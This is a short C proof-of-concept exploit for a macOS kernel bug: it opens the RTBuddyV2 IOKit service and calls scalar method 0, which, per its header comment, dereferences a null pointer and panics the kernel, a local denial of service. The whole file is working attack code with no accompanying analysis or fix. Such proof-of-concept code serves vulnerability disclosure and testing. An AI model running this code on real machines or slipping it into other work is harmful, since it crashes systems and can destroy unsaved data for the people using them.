/*
 * RTBuddyV2 local DoS PoC
 *
 * Opens a connection to the RTBuddyV2 IOKit service and calls
 * scalar method 0. The driver's this pointer is null, so any
 * method call triggers a null pointer dereference and kernel panic.
 */

#include <IOKit/IOKitLib.h>
#include <stdio.h>

int main(int argc, const char * argv[]) {
    kern_return_t   kr;
    mach_port_t     masterPort;
    io_service_t    service;
    io_connect_t connection;

    kr = IOMainPort(MACH_PORT_NULL, &masterPort);
    if (kr != KERN_SUCCESS) {
        printf("Failed to get main port: 0x%x\n", kr);
        exit(-1);
    }

    service = IOServiceGetMatchingService(masterPort, IOServiceMatching("RTBuddyV2"));
    kr = IOServiceOpen(service, mach_task_self(), 0, &connection);
    if (kr != KERN_SUCCESS) {
        printf("IOServiceOpen failed: 0x%x\n", kr);
        exit(-1);
    }
    uint64_t inputs[2] = {0};

    kr = IOConnectCallScalarMethod(connection, 0, &inputs, 2, NULL, NULL);
    if (kr != KERN_SUCCESS) {
        printf("call scalar method failed: 0x%x\n", kr);
        exit(-1);
    }
    printf("done");
    return 0;
}
